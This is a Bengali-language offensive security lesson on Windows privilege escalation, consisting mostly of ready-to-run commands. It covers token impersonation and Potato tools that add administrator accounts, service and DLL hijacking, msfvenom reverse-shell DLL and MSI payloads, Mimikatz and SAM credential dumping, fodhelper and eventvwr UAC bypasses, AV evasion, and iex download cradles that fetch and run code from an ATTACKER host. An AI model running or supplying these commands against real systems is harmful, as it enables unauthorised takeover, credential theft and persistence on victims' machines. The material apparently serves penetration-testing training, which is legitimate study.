# ক্লাস ১৯: Windows Privilege Escalation — Token, Service, Registry, AlwaysInstall 🪟

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Windows basics, ক্লাস ০৪

---

## 🎯 এই ক্লাসে যা শিখব

- WinPEAS ও manual enum
- Token impersonation (SeImpersonatePrivilege)
- Potato attacks (Hot/Sweet/Rogue)
- Service misconfiguration
- Unquoted service paths
- DLL hijacking
- AlwaysInstallElevated
- Registry autoruns
- Password hunting
- UAC bypass

---

## 🔍 Windows Enumeration

```powershell
# ══════════════════════════════════════
# BASIC INFO
# ══════════════════════════════════════
whoami
whoami /priv          # privileges!
whoami /groups        # groups (look for high-priv)
net user              # list local users
net localgroup administrators  # admins
systeminfo            # OS + patches
hostname

# Key privileges to look for:
# SeImpersonatePrivilege  → Potato Attack!
# SeDebugPrivilege        → Dump LSASS
# SeBackupPrivilege       → Read any file
# SeRestorePrivilege      → Write any file
# SeTakeOwnershipPrivilege → Take ownership
# SeLoadDriverPrivilege   → Load drivers
# SeCreateTokenPrivilege  → Create tokens

# ══════════════════════════════════════
# NETWORK INFO
# ══════════════════════════════════════
ipconfig /all
route print
netstat -ano           # connections + PIDs
arp -a                 # ARP cache (other hosts)

# ══════════════════════════════════════
# SERVICES
# ══════════════════════════════════════
sc query              # all services status
sc qc ServiceName     # query service config
wmic service get name,displayname,pathname,startmode  # all services
Get-Service | Where-Object {$_.Status -eq "Running"}

# ══════════════════════════════════════
# SCHEDULED TASKS
# ══════════════════════════════════════
schtasks /query /fo LIST /v | findstr /i "task\|run\|path"
Get-ScheduledTask | Where-Object {$_.TaskPath -notlike "\Microsoft*"}

# ══════════════════════════════════════
# REGISTRY
# ══════════════════════════════════════
reg query HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SYSTEM\CurrentControlSet\Services

# Credentials in registry:
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

```cmd
:: ══════════════════════════════════════
:: CREDENTIAL HUNTING
:: ══════════════════════════════════════
:: Saved credentials:
cmdkey /list

:: Config files containing passwords:
findstr /si "password" *.xml *.txt *.ini *.config
dir /s *pass* *cred* *vnc* *.config

:: IIS config:
type C:\inetpub\wwwroot\web.config | findstr password

:: WiFi passwords:
netsh wlan show profiles
netsh wlan show profile name="NETWORK" key=clear

:: Putty sessions:
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
```

---

## 🤖 WinPEAS Automation

```powershell
# Download WinPEAS (on target):
# Option 1: GitHub (if internet):
certutil -urlcache -f https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASx64.exe winpeas.exe

# Option 2: Transfer from attacker:
# Attacker: python3 -m http.server 8080
# Target:
certutil -urlcache -f http://ATTACKER:8080/winpeas.exe winpeas.exe
# Or PowerShell:
(New-Object System.Net.WebClient).DownloadFile("http://ATTACKER:8080/winpeas.exe", "C:\Temp\winpeas.exe")
iwr -uri http://ATTACKER:8080/winpeas.exe -OutFile C:\Temp\winpeas.exe

# Run:
.\winpeas.exe
.\winpeas.exe quiet    # less output
.\winpeas.exe cmd      # cmd version (for old systems)

# Color-coded output:
# RED = Highly probable privesc vector!
# YELLOW = Interesting
```

---

## 🥔 Token Impersonation / Potato Attacks

```powershell
# SeImpersonatePrivilege → Can impersonate other users' tokens
# IIS/SQL Server/AppPool accounts usually have this!

# Check if you have it:
whoami /priv | findstr /i "impersonate"
# SeImpersonatePrivilege: Enabled → POTATO TIME!

# ══════════════════════════════════════
# PrintSpoofer (Windows 10/Server 2019)
# ══════════════════════════════════════
# Transfer to target:
.\PrintSpoofer.exe -i -c cmd   # interactive cmd as SYSTEM
.\PrintSpoofer.exe -c "whoami > C:\Temp\output.txt"

# ══════════════════════════════════════
# RoguePotato (Windows Server)
# ══════════════════════════════════════
# On attacker:
socat tcp-listen:135,reuseaddr,fork tcp:TARGET:9999

# On target:
.\RoguePotato.exe -r ATTACKER_IP -e "cmd.exe /c whoami > C:\output.txt" -l 9999

# ══════════════════════════════════════
# GodPotato (most versatile, 2023+)
# ══════════════════════════════════════
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "cmd /c net user hacker Password123 /add && net localgroup administrators hacker /add"

# ══════════════════════════════════════
# Sweet Potato (older systems)
# ══════════════════════════════════════
.\SweetPotato.exe -a "whoami"
.\SweetPotato.exe -a "cmd /c net user admin Password123! /add && net localgroup Administrators admin /add"
```

---

## 🔧 Service Misconfigurations

```powershell
# ══════════════════════════════════════
# WEAK SERVICE PERMISSIONS
# ══════════════════════════════════════
# Can we modify service binary or config?

# accesschk (Sysinternals):
.\accesschk.exe /accepteula -uwcqv "Authenticated Users" *
# Look for: RW (Read+Write) = modifiable service!

# Or with PowerShell:
Get-Acl "HKLM:\System\CurrentControlSet\Services\VulnService" | Format-List

# If service config writable:
sc config VulnService binpath= "cmd.exe /c net user hacker Hacker123! /add"
sc stop VulnService; sc start VulnService

# ══════════════════════════════════════
# UNQUOTED SERVICE PATHS
# ══════════════════════════════════════
# Service path with spaces, no quotes:
# C:\Program Files\My Service\service.exe
# Windows tries:
# C:\Program.exe
# C:\Program Files\My.exe
# C:\Program Files\My Service\service.exe

# Find unquoted:
wmic service get name,displayname,pathname,startmode | \
    findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

# PowerShell:
Get-Process | Where-Object {$_.Path -match ' ' -and $_.Path -notmatch '"'}

# Exploit:
# Find writable dir in path:
.\accesschk.exe /accepteula -dqv "C:\Program Files\"
# If C:\Program Files\ writable, create C:\Program.exe!

sc stop "VulnService"
# Copy malicious binary to: C:\Program.exe
copy shell.exe "C:\Program.exe"
sc start "VulnService"
# → C:\Program.exe (your shell) runs as SYSTEM!

# ══════════════════════════════════════
# WRITABLE SERVICE BINARY
# ══════════════════════════════════════
# Service runs: C:\vuln\service.exe
# If you can write service.exe → replace with malicious!
copy malicious.exe C:\vuln\service.exe
sc stop service; sc start service
```

---

## 📂 DLL Hijacking

```powershell
# Windows DLL search order:
# 1. Same directory as EXE
# 2. C:\Windows\System32
# 3. C:\Windows\System
# 4. C:\Windows
# 5. Current directory
# 6. PATH directories

# If application loads missing DLL and we can write to its directory → WIN!

# Find DLL hijacking with Process Monitor (Sysinternals):
# Filter: Result = "NAME NOT FOUND" AND Path ends with ".dll"

# Procmon filter: Operation → Process Create + CreateFile
# Add filter: Path ends with .dll AND Result is NAME NOT FOUND

# Create malicious DLL:
# msfvenom payload:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 \
    -f dll -o malicious.dll

# Custom DLL (C):
# #include <windows.h>
# BOOL WINAPI DllMain(HINSTANCE hi, DWORD reason, void *reserved) {
#     if (reason == DLL_PROCESS_ATTACH) {
#         system("cmd.exe /c net user hacker Pass123 /add");
#         system("cmd.exe /c net localgroup Administrators hacker /add");
#     }
#     return TRUE;
# }

# Copy DLL to target location → restart service/process
```

---

## 📦 AlwaysInstallElevated

```powershell
# Registry keys that allow MSI files to install as SYSTEM!

# Check:
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Both must be 1 for exploit to work

# Create malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 \
    -f msi -o malicious.msi

# Run on target:
msiexec /quiet /qn /i malicious.msi    # silently run as SYSTEM!
```

---

## 🔏 Credential Dumping

```powershell
# ══════════════════════════════════════
# MIMIKATZ (king of credential dumping)
# ══════════════════════════════════════
# Download: github.com/gentilkiwi/mimikatz

# From Meterpreter:
load kiwi
creds_all
lsa_dump_sam
lsa_dump_secrets

# Standalone:
.\mimikatz.exe
privilege::debug               # enable debug privilege
token::elevate                 # elevate to SYSTEM
sekurlsa::logonpasswords       # dump all creds!
sekurlsa::wdigest             # plaintext passwords (older)
sekurlsa::msv                 # NTLM hashes
lsadump::sam                  # SAM file hashes
lsadump::dcsync /user:Administrator  # DCSync!
lsadump::lsa /patch           # LSA secrets

# ══════════════════════════════════════
# SAM DUMP (offline)
# ══════════════════════════════════════
# Copy SAM + SYSTEM hive:
reg save HKLM\sam C:\Temp\sam
reg save HKLM\system C:\Temp\system
# Or VSS:
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM .

# On attacker: extract hashes
impacket-secretsdump -sam sam -system system LOCAL
```

---

## 🛡️ UAC Bypass

```powershell
# UAC: User Account Control — prompts before elevation
# Bypass = elevate without prompt!

# ══════════════════════════════════════
# METHOD 1: fodhelper.exe
# ══════════════════════════════════════
# Trusted executable that auto-elevates and reads registry:
New-Item "HKCU:\software\classes\ms-settings\shell\open\command"
New-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" `
    -Name "DelegateExecute" -Value ""
Set-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" `
    -Name "(Default)" -Value "cmd /c start cmd.exe"
Start-Process fodhelper.exe
# → New elevated CMD!

# ══════════════════════════════════════
# METHOD 2: eventvwr.exe (classic)
# ══════════════════════════════════════
$cmd = "cmd /c start cmd.exe"
New-Item "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\mscfile\shell\open\command" `
    "(default)" $cmd
Start-Process eventvwr.exe
Start-Sleep 3
Remove-Item "HKCU:\Software\Classes\mscfile" -Recurse

# ══════════════════════════════════════
# AUTOMATED: UACME
# ══════════════════════════════════════
# github.com/hfiref0x/UACME
# 60+ UAC bypass methods!
UACMe.exe 33 cmd.exe   # method 33, run cmd.exe elevated
```

---

## 🎩 Pro Tips

```powershell
# Tip 1: PowerShell download cradle (transfer files)
(New-Object Net.WebClient).DownloadFile("http://ATTACKER/file.exe", "C:\Temp\file.exe")
iex (New-Object Net.WebClient).DownloadString("http://ATTACKER/script.ps1")

# Tip 2: Bypass execution policy
powershell -ep bypass -c "IEX ..."
powershell -EncodedCommand BASE64_ENCODED_CMD

# Tip 3: AV evasion for WinPEAS
# Rename:
copy winpeas.exe svchost.exe
# Run in memory:
$url = "http://ATTACKER/winpeas.exe"
$wc = New-Object System.Net.WebClient
$data = $wc.DownloadData($url)
[System.Reflection.Assembly]::Load($data).EntryPoint.Invoke($null, [object[]]@([string[]]@()))

# Tip 4: Check all users' run keys
cd HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion
ls Run; ls RunOnce

# Tip 5: PowerUp (PowerSploit)
# Auto-checks for common privesc:
iex(iwr http://ATTACKER/PowerUp.ps1)
Invoke-AllChecks   # check everything
```

---

## ✅ চেকলিস্ট

- [ ] WinPEAS রান করেছি ও critical findings পেয়েছি
- [ ] SeImpersonatePrivilege check করেছি
- [ ] PrintSpoofer/GodPotato দিয়ে SYSTEM পেয়েছি
- [ ] Unquoted service path exploit করেছি
- [ ] AlwaysInstallElevated attack করেছি
- [ ] Mimikatz দিয়ে credential dump করেছি
- [ ] UAC bypass করেছি
- [ ] HackTheBox Windows privesc box complete করেছি
